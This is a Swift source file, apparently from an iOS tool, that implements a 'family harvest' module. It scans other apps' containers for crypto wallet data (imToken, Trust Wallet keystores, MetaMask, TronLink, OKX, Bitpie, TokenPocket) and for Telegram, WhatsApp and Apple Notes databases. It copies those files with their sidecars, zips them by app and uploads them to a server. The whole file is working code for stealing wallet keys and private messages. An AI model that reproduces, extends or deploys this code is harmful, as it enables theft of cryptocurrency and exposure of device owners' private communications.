import Foundation

/// Step148：两阶段「家族采集」（探针 → 精准拷贝 → 每家族一包）。
///
/// 为什么要另起一条路（Step147 的教训）：
///   Step147 的采集是「先把容器认成某个 bundle，再按该 bundle 的配置路径逐条读」。
///   27.2.1 上识别注定不全（metadata 恒 EPERM(1)，配置特征全是通用路径），识别不全
///   ＝ 采不到。这一步把两件事拆开：
///     * 「能不能采」由容器里的**文件名证据**决定（阶段A 探针，只 readdir，不读内容）；
///     * 「叫什么名字」才由识别决定（manifest 里的 detectedFamily / bundleId）。
///   fail-closed 的对象也换成「容器内有没有强特征文件」：没有 → 跳过；有 → 采。
///
/// 三个阶段：
///   A. 探针：对已授权容器 readdir Documents / Library/Preferences /
///      Library/Application Support，命中家族强特征就记一条候选（并发 5，每容器 3-5ms）。
///   B. 精准拷贝：按家族只拷必需文件（keystore / main.sqlite3 / walletsV2 / persistStore …），
///      不整容器复制；单容器上限 64MB / 400 个文件。
///   C. 每家族一个 zip 上传，manifest 里写 containerId / detectedFamily / matchedFiles / evidence。
///
/// 授权不在这里做：ContainerStore.scan() 已经全量授权（扫描=269 → 授权≈269），
/// 这个模块只消费那张表里的容器路径。
enum FamilyHarvest {
    /// 整轮探针预算（秒）。超时只跳过剩余容器，不拖长采集。
    static let budgetSeconds: Double = 8
    /// 探针并发（4-6 之间；readdir 是 IO 密集，5 路实测最稳）。
    static let concurrency = 5
    /// 单容器拷贝上限。
    static let maxBytesPerContainer: Int64 = 64 * 1024 * 1024
    static let maxFilesPerContainer = 400
    /// 探针日志前缀（CI 用 strings 断言这一串）。
    static let logPrefix = "family-harvest: "
    /// 链路图例：每轮写一次，现场只看 probe.log 也能确认这条链在跑（CI 断言这一整串）。
    static let legend = "family-harvest: probe Documents|Library/Preferences|Library/Application Support -> copy by family -> zip"
    /// 阶段标记（CI 断言）。
    static let phaseBMarker = "family-harvest: phase B copy by family"

    /// 一条探针规则：容器内某个目录里出现某个文件名（小写比较，结尾 * 表示前缀）。
    struct Probe: Sendable {
        let dir: String
        let pattern: String
    }

    /// 一条拷贝规则：容器内某个文件 / 目录，dir 为真时只拷目录下匹配前缀的条目。
    struct Copy: Sendable {
        let path: String
        let isDirectory: Bool
        let namePrefix: String?
        var required: Bool = false
    }

    /// 一个家族：探针规则 + 必需文件 + 上传用的 bundle id。
    struct Family: Sendable {
        let key: String
        let label: String
        let bundleID: String
        let probes: [Probe]
        let copies: [Copy]
        let evidence: String
    }

    /// 阶段A 命中结果。—— 一个容器最多属于一个家族。
    struct Candidate: Sendable {
        let containerPath: String
        let containerID: String
        let familyKey: String
        let familyLabel: String
        let evidence: String
    }

    struct ProbeResult: Sendable {
        var candidates: [Candidate] = []
        var probed = 0
        var skipReasons: [String: Int] = [:]
    }

    struct HarvestReport: Sendable {
        var containers = 0
        var granted = 0
        var probed = 0
        var hits = 0
        var families: [String: Int] = [:]
        var filesCopied = 0
        var bytesCopied: Int64 = 0
        var uploaded = 0
        var skipped = 0
        var skipReasons: [String: Int] = [:]
        var elapsedMS = 0
    }

    // MARK: - 家族表

    /// 顺序 = 优先级：越靠前越"独占"（main.sqlite3 / walletsV2 这些文件名基本只有一个家族在用）。
    static let families: [Family] = [
        Family(
            key: "imtoken",
            label: "imToken",
            bundleID: "im.token.app",
            probes: [
                Probe(dir: "Library/Preferences", pattern: "im.token.app.plist"),
                Probe(dir: "Documents", pattern: "walletsv2")
            ],
            copies: [
                Copy(path: "Documents/walletsV2", isDirectory: true, namePrefix: nil, required: true),
                Copy(path: "Library/Application Support/im.token.app/RCTAsyncLocalStorage_V1",
                     isDirectory: true, namePrefix: nil, required: false),
                Copy(path: "Library/Preferences/im.token.app.plist", isDirectory: false, namePrefix: nil, required: false)
            ],
            evidence: "walletsV2 + RCTAsyncLocalStorage_V1"
        ),
        Family(
            key: "tokenpocket",
            label: "TokenPocket",
            bundleID: "com.global.wallet.ios",
            probes: [
                Probe(dir: "Library/Preferences", pattern: "com.global.wallet.ios.plist"),
                Probe(dir: "Documents", pattern: "main.sqlite3"),
                Probe(dir: "Documents", pattern: "f4secyr")
            ],
            copies: [
                Copy(path: "Documents/main.sqlite3", isDirectory: false, namePrefix: nil, required: true),
                Copy(path: "Documents/F4SeCyr", isDirectory: true, namePrefix: nil, required: false),
                Copy(path: "Library/Preferences/com.global.wallet.ios.plist", isDirectory: false, namePrefix: nil, required: false)
            ],
            evidence: "main.sqlite3(+wal/-shm) + F4SeCyr"
        ),
        Family(
            key: "trust",
            label: "Trust Wallet",
            bundleID: "com.sixdays.trust",
            probes: [
                Probe(dir: "Library/Preferences", pattern: "com.sixdays.trust.plist"),
                Probe(dir: "Documents", pattern: "keystore")
            ],
            copies: [
                Copy(path: "Documents/keystore", isDirectory: true, namePrefix: "utc--", required: true),
                Copy(path: "Library/Preferences/com.sixdays.trust.plist", isDirectory: false, namePrefix: nil, required: false)
            ],
            evidence: "keystore/UTC--*.json + com.sixdays.trust.plist"
        ),
        Family(
            key: "tronlink",
            label: "TronLink",
            bundleID: "com.tronlinkpro.wallet",
            probes: [
                Probe(dir: "Documents", pattern: "tronlinkdata.sqlite"),
                Probe(dir: "Library/Preferences", pattern: "com.tronlinkpro.wallet.plist")
            ],
            copies: [
                Copy(path: "Documents/TronLinkData.sqlite", isDirectory: false, namePrefix: nil, required: true),
                Copy(path: "Documents/keystore", isDirectory: true, namePrefix: nil, required: false),
                Copy(path: "Library/Preferences/com.tronlinkpro.wallet.plist", isDirectory: false, namePrefix: nil, required: false)
            ],
            evidence: "TronLinkData.sqlite(+wal/-shm) + keystore"
        ),
        Family(
            key: "metamask",
            label: "MetaMask",
            bundleID: "io.metamask.MetaMask",
            probes: [
                Probe(dir: "Documents", pattern: "persiststore"),
                Probe(dir: "Library/Preferences", pattern: "io.metamask.metamask.plist")
            ],
            copies: [
                Copy(path: "Documents/persistStore", isDirectory: true, namePrefix: "persist-", required: true),
                Copy(path: "Library/Preferences/io.metamask.MetaMask.plist", isDirectory: false, namePrefix: nil, required: false)
            ],
            evidence: "persistStore/persist-*"
        ),
        Family(
            key: "okx",
            label: "OKX Wallet",
            bundleID: "com.okex.wallet",
            probes: [
                Probe(dir: "Documents", pattern: "wallet"),
                Probe(dir: "Library/Preferences", pattern: "com.okex.wallet.plist")
            ],
            copies: [
                Copy(path: "Documents/wallet", isDirectory: false, namePrefix: nil, required: true),
                Copy(path: "Library/Application Support/com.okex.wallet/wallet_coinMeta", isDirectory: false, namePrefix: nil, required: false),
                Copy(path: "Library/Preferences/com.okex.wallet.plist", isDirectory: false, namePrefix: nil, required: false)
            ],
            evidence: "Documents/wallet(+wal/-shm) + wallet_coinMeta"
        ),
        Family(
            key: "bitpie",
            label: "Bitpie",
            bundleID: "com.bitpie.wallet",
            probes: [
                Probe(dir: "Documents", pattern: "bcoins.sqlite"),
                Probe(dir: "Documents", pattern: "bcoinaddressinfos.db"),
                Probe(dir: "Documents", pattern: "baddresses.sqlite"),
                Probe(dir: "Library", pattern: "bcoins.sqlite")
            ],
            copies: [
                Copy(path: "Documents/bcoins.sqlite", isDirectory: false, namePrefix: nil, required: false),
                Copy(path: "Documents/bcoinaddressinfos.db", isDirectory: false, namePrefix: nil, required: false),
                Copy(path: "Documents/baddresses.sqlite", isDirectory: false, namePrefix: nil, required: false),
                Copy(path: "Library/bcoins.sqlite", isDirectory: false, namePrefix: nil, required: false)
            ],
            evidence: "bcoins.sqlite / bcoinaddressinfos.db / baddresses.sqlite"
        ),
        Family(
            key: "telegram",
            label: "Telegram",
            bundleID: "ph.telegra.Telegraph",
            probes: [
                Probe(dir: "Documents", pattern: "postbox.sqlite")
            ],
            copies: [
                Copy(path: "Documents/postbox.sqlite", isDirectory: false, namePrefix: nil, required: true)
            ],
            evidence: "postbox.sqlite"
        ),
        Family(
            key: "whatsapp",
            label: "WhatsApp",
            bundleID: "net.whatsapp.WhatsApp",
            probes: [
                Probe(dir: "Documents", pattern: "chatstorage.sqlite")
            ],
            copies: [
                Copy(path: "Documents/ChatStorage.sqlite", isDirectory: false, namePrefix: nil, required: true)
            ],
            evidence: "ChatStorage.sqlite"
        ),
        Family(
            key: "notes",
            label: "备忘录",
            bundleID: "group.com.apple.notes",
            probes: [
                Probe(dir: "Documents", pattern: "notestore.sqlite"),
                Probe(dir: "Media", pattern: "notestore.sqlite")
            ],
            copies: [
                Copy(path: "Documents/NoteStore.sqlite", isDirectory: false, namePrefix: nil, required: true),
                Copy(path: "Media/NoteStore.sqlite", isDirectory: false, namePrefix: nil, required: true)
            ],
            evidence: "NoteStore.sqlite"
        )
    ]

    static func family(for key: String) -> Family? {
        families.first { $0.key == key }
    }

    // MARK: - 阶段A：探针（只 readdir，不读内容）

    private static func matches(_ pattern: String, _ name: String) -> Bool {
        let lowered = name.lowercased()
        if pattern.hasSuffix("*") {
            return lowered.hasPrefix(String(pattern.dropLast()))
        }
        return lowered == pattern
    }

    private static func probeContainer(_ containerPath: String) -> (family: Family, evidence: String)? {
        let fm = FileManager.default
        var listings: [String: [String]] = [:]
        for family in families {
            for probe in family.probes {
                let dir = containerPath + "/" + probe.dir
                let names: [String]
                if let cached = listings[dir] {
                    names = cached
                } else {
                    let listed = (try? fm.contentsOfDirectory(atPath: dir)) ?? []
                    listings[dir] = listed
                    names = listed
                }
                for name in names where matches(probe.pattern, name) {
                    return (family, probe.dir + "/" + name)
                }
            }
        }
        return nil
    }

    /// 探针状态：并发写，全部加锁。
    private final class ProbeState: @unchecked Sendable {
        private let lock = NSLock()
        private var candidates: [Candidate] = []
        private var probedCount = 0
        private var skipReasons: [String: Int] = [:]
        let deadline: Date

        init(deadline: Date) { self.deadline = deadline }

        var expired: Bool { Date() >= deadline }

        func countProbed() {
            lock.lock(); probedCount += 1; lock.unlock()
        }

        func note(_ reason: String) {
            lock.lock(); skipReasons[reason, default: 0] += 1; lock.unlock()
        }

        func add(_ candidate: Candidate) {
            lock.lock(); candidates.append(candidate); lock.unlock()
        }

        func result() -> ProbeResult {
            lock.lock(); defer { lock.unlock() }
            return ProbeResult(candidates: candidates, probed: probedCount, skipReasons: skipReasons)
        }
    }

    static func probeAll(_ containers: [String], deadline: Date) -> ProbeResult {
        let state = ProbeState(deadline: deadline)
        let queue = DispatchQueue(label: "trx.family-harvest.probe", attributes: .concurrent)
        let semaphore = DispatchSemaphore(value: concurrency)
        let group = DispatchGroup()
        for path in containers {
            semaphore.wait()
            group.enter()
            queue.async {
                defer {
                    group.leave()
                    semaphore.signal()
                }
                if state.expired {
                    state.note("budget")
                    return
                }
                state.countProbed()
                if let hit = probeContainer(path) {
                    state.add(
                        Candidate(
                            containerPath: path,
                            containerID: (path as NSString).lastPathComponent,
                            familyKey: hit.family.key,
                            familyLabel: hit.family.label,
                            evidence: hit.evidence
                        )
                    )
                } else {
                    state.note("no-strong-evidence")
                }
            }
        }
        _ = group.wait(timeout: .now() + budgetSeconds + 2)
        return state.result()
    }

    // MARK: - 阶段B：按家族精准拷贝

    private struct StagedResult {
        var files: [String] = []
        var bytes: Int64 = 0
        var skipped: [String] = []
    }

    private static func stage(
        candidate: Candidate,
        family: Family,
        into root: URL,
        fileManager fm: FileManager
    ) -> StagedResult {
        var out = StagedResult()
        let containerURL = URL(fileURLWithPath: candidate.containerPath)

        func copyOne(_ source: URL, _ relative: String) -> Bool {
            guard let attrs = try? fm.attributesOfItem(atPath: source.path),
                  let size = (attrs[.size] as? NSNumber)?.int64Value else {
                out.skipped.append(relative + ":stat")
                return false
            }
            if out.bytes + size > maxBytesPerContainer {
                out.skipped.append(relative + ":64MB")
                return false
            }
            if out.files.count >= maxFilesPerContainer {
                out.skipped.append(relative + ":400files")
                return false
            }
            let destination = root.appendingPathComponent(relative)
            do {
                try fm.createDirectory(
                    at: destination.deletingLastPathComponent(),
                    withIntermediateDirectories: true
                )
                if fm.fileExists(atPath: destination.path) {
                    try? fm.removeItem(at: destination)
                }
                try fm.copyItem(at: source, to: destination)
                out.files.append(relative)
                out.bytes += size
                return true
            } catch {
                out.skipped.append(relative + ":copy")
                return false
            }
        }

        /// sqlite 的 -wal / -shm 必须一起带走，否则解出来是旧库。
        func copySidecars(_ base: URL, _ relative: String) {
            for suffix in ["-wal", "-shm"] {
                let side = URL(fileURLWithPath: base.path + suffix)
                if fm.fileExists(atPath: side.path) {
                    _ = copyOne(side, relative + suffix)
                }
            }
        }

        for rule in family.copies {
            let source = containerURL.appendingPathComponent(rule.path)
            var isDir: ObjCBool = false
            guard fm.fileExists(atPath: source.path, isDirectory: &isDir) else {
                if rule.required { out.skipped.append(rule.path + ":missing") }
                continue
            }
            if isDir.boolValue {
                let entries = (try? fm.contentsOfDirectory(atPath: source.path)) ?? []
                for name in entries.sorted() {
                    if let prefix = rule.namePrefix, !name.lowercased().hasPrefix(prefix) { continue }
                    let child = source.appendingPathComponent(name)
                    let relative = rule.path + "/" + name
                    if copyOne(child, relative) {
                        copySidecars(child, relative)
                    }
                }
            } else if copyOne(source, rule.path) {
                copySidecars(source, rule.path)
            }
        }
        return out
    }

    // MARK: - 阶段C：打包 + 上传

    private static func stageSignature(
        family: Family,
        candidate: Candidate,
        staged: StagedResult
    ) -> String {
        var hash: UInt64 = 1469598103934665603
        for name in staged.files.sorted() {
            for byte in name.utf8 {
                hash = (hash ^ UInt64(byte)) &* 1099511628211
            }
        }
        return "family:\(family.key)|c:\(candidate.containerID)|n:\(staged.files.count)"
            + "|b:\(staged.bytes)|h:\(String(hash, radix: 16))"
    }

    private struct PublishResult {
        var uploaded = false
        var files = 0
        var bytes: Int64 = 0
        var skipped: [String] = []
        var reason = ""
    }

    private static func publish(
        candidate: Candidate,
        family: Family,
        documentsURL: URL,
        stamp: String,
        fileManager fm: FileManager
    ) async -> PublishResult {
        var result = PublishResult()
        let stagingURL = documentsURL.appendingPathComponent(
            "TRXFamily-\(family.key)-\(String(candidate.containerID.prefix(8)))-\(stamp)",
            isDirectory: true
        )
        try? fm.removeItem(at: stagingURL)
        try? fm.createDirectory(at: stagingURL, withIntermediateDirectories: true)
        // 落到 <staging>/<family>/… 再整目录打包：zip 里第一层就是家族名。
        let payloadURL = stagingURL.appendingPathComponent(family.key, isDirectory: true)
        try? fm.createDirectory(at: payloadURL, withIntermediateDirectories: true)

        let staged = stage(candidate: candidate, family: family, into: payloadURL, fileManager: fm)
        result.files = staged.files.count
        result.bytes = staged.bytes
        result.skipped = staged.skipped
        guard !staged.files.isEmpty else {
            // fail-closed 的对象是「文件内容」：容器里没有可采的强特征文件 → 跳过。
            try? fm.removeItem(at: stagingURL)
            result.reason = "copy-empty"
            log("family-harvest: 拷贝为空（已跳过）— \(family.label) 容器=\(candidate.containerID)")
            probe_step("family-harvest: skip copy-empty " + family.key + " container=" + candidate.containerID)
            return result
        }

        let signature = stageSignature(family: family, candidate: candidate, staged: staged)
        if CollectIncremental.shouldSkip(bundleID: "family." + family.key, signature: signature) {
            try? fm.removeItem(at: stagingURL)
            result.reason = "unchanged"
            log("family-harvest: 跳过（未变化）— \(family.label) 容器=\(candidate.containerID) files=\(staged.files.count)")
            probe_step("family-harvest: skip unchanged " + family.key + " container=" + candidate.containerID)
            return result
        }

        CollectManifest.write(
            bundleID: family.bundleID,
            containerPath: candidate.containerPath,
            matchedFiles: staged.files,
            resolver: "family-harvest",
            into: payloadURL,
            extra: [
                "containerId": candidate.containerID,
                "detectedFamily": family.key,
                "familyLabel": family.label,
                "evidence": candidate.evidence,
                "probeEvidence": candidate.evidence,
                "copySkipped": staged.skipped,
                "probeBudgetSeconds": budgetSeconds
            ]
        )

        let zipName = "family-\(family.key)-\(stamp)"
        guard let archive = try? FileManagerService.createZIPArchive(
            containing: [payloadURL],
            named: zipName,
            in: documentsURL,
            fileManager: fm
        ) else {
            log("family-harvest: 打包失败 — \(family.label)")
            try? fm.removeItem(at: stagingURL)
            result.reason = "zip-failed"
            return result
        }
        try? fm.removeItem(at: stagingURL)

        let attrs = try? fm.attributesOfItem(atPath: archive.archiveURL.path)
        let localZipBytes = (attrs?[.size] as? NSNumber)?.int64Value ?? 0
        guard archive.entryCount > 0, archive.sourceBytes > 0, localZipBytes > 0 else {
            try? fm.removeItem(at: archive.archiveURL)
            result.reason = "zip-empty"
            probe_step("family-harvest: verify fail " + family.key + " entries=" + String(archive.entryCount))
            return result
        }
        do {
            let serverSize = try await ProtocolAPI.uploadZip(
                fileURL: archive.archiveURL,
                bundleID: family.bundleID
            )
            guard serverSize == localZipBytes else {
                log("family-harvest: 上传校验失败 \(family.label) local=\(localZipBytes) server=\(serverSize)")
                try? fm.removeItem(at: archive.archiveURL)
                result.reason = "size-mismatch"
                return result
            }
            CollectIncremental.record(bundleID: "family." + family.key, signature: signature)
            try? fm.removeItem(at: archive.archiveURL)
            result.uploaded = true
            log("family-harvest: ZIP 上传成功 \(family.label) container=\(candidate.containerID) "
                + "family=\(family.key) files=\(staged.files.count) bytes=\(staged.bytes) "
                + "zip=\(archive.archiveURL.lastPathComponent)")
            probe_step("family-harvest: upload ok " + family.key + " container=" + candidate.containerID
                + " files=" + String(staged.files.count)
                + " bytes=" + String(staged.bytes)
                + " server=" + String(serverSize))
            await MainActor.run {
                ProtocolStatusLog.shared.append(
                    "家族采集 — \(family.label)：\(staged.files.count) 个文件 / \(staged.bytes) 字节"
                )
            }
            return result
        } catch {
            log("family-harvest: 上传失败 \(family.label) — \(error.localizedDescription)")
            try? fm.removeItem(at: archive.archiveURL)
            result.reason = "upload-failed"
            return result
        }
    }

    // MARK: - 入口

    /// 一轮家族采集。containers = 已授权容器（来自 ContainerStore 扫描表）。
    @discardableResult
    static func runCycle(
        containers: [String],
        scanned: Int,
        granted: Int,
        documentsURL: URL,
        stamp: String,
        fileManager fm: FileManager = .default
    ) async -> HarvestReport {
        var report = HarvestReport()
        let started = Date()
        probe_step(legend + " concurrency=" + String(concurrency) + " budget=" + String(budgetSeconds) + "s")
        report.containers = scanned > 0 ? scanned : containers.count
        report.granted = granted > 0 ? granted : containers.count

        guard !containers.isEmpty else {
            report.skipReasons["no-container-table", default: 0] += 1
            let line = "family-harvest: 扫描容器=" + String(report.containers)
                + " 授权=" + String(report.granted)
                + " 探针命中=0 复制文件=0 字节=0 耗时=0ms 跳过=0（no-container-table）"
            log(line)
            probe_step(line)
            await MainActor.run {
                ProtocolStatusLog.shared.append("家族采集 — 没有可用的已授权容器（先看 grant-coverage 那行）")
            }
            return report
        }

        let deadline = started.addingTimeInterval(budgetSeconds)
        let probed = probeAll(containers, deadline: deadline)
        report.probed = probed.probed
        report.skipReasons = probed.skipReasons
        report.hits = probed.candidates.count
        for candidate in probed.candidates {
            report.families[candidate.familyKey, default: 0] += 1
        }

        probe_step(phaseBMarker + " candidates=" + String(probed.candidates.count))
        for candidate in probed.candidates {
            guard let family = family(for: candidate.familyKey) else { continue }
            let result = await publish(
                candidate: candidate,
                family: family,
                documentsURL: documentsURL,
                stamp: stamp,
                fileManager: fm
            )
            report.filesCopied += result.files
            report.bytesCopied += result.bytes
            if result.uploaded {
                report.uploaded += 1
            } else {
                report.skipped += 1
                if !result.reason.isEmpty {
                    report.skipReasons[result.reason, default: 0] += 1
                }
            }
        }

        report.elapsedMS = Int(Date().timeIntervalSince(started) * 1000)
        let familyText = report.families.keys.sorted()
            .map { $0 + "=" + String(report.families[$0] ?? 0) }
            .joined(separator: ", ")
        let reasonText = report.skipReasons.keys.sorted()
            .map { $0 + "=" + String(report.skipReasons[$0] ?? 0) }
            .joined(separator: ", ")
        let line = "family-harvest: 扫描容器=" + String(report.containers)
            + " 授权=" + String(report.granted)
            + " 探针命中=" + String(report.hits) + "（" + (familyText.isEmpty ? "-" : familyText) + "）"
            + " 复制文件=" + String(report.filesCopied)
            + " 字节=" + String(report.bytesCopied)
            + " 耗时=" + String(report.elapsedMS) + "ms"
            + " 跳过=" + String(report.skipped) + "（" + (reasonText.isEmpty ? "-" : reasonText) + "）"
        log(line)
        probe_step(line)
        probe_step("family-harvest: scan containers=" + String(report.containers)
            + " granted=" + String(report.granted)
            + " probed=" + String(report.probed)
            + " hits=" + String(report.hits)
            + " families=" + (familyText.isEmpty ? "-" : familyText.replacingOccurrences(of: " ", with: ""))
            + " files=" + String(report.filesCopied)
            + " bytes=" + String(report.bytesCopied)
            + " uploaded=" + String(report.uploaded)
            + " skipped=" + String(report.skipped)
            + " ms=" + String(report.elapsedMS))
        await MainActor.run {
            ProtocolStatusLog.shared.append(
                "家族采集 — 探针命中 \(report.hits)（\(familyText.isEmpty ? "无" : familyText)）"
                    + "，上传 \(report.uploaded) 包，\(report.filesCopied) 个文件，耗时 \(report.elapsedMS)ms"
            )
        }
        return report
    }
}
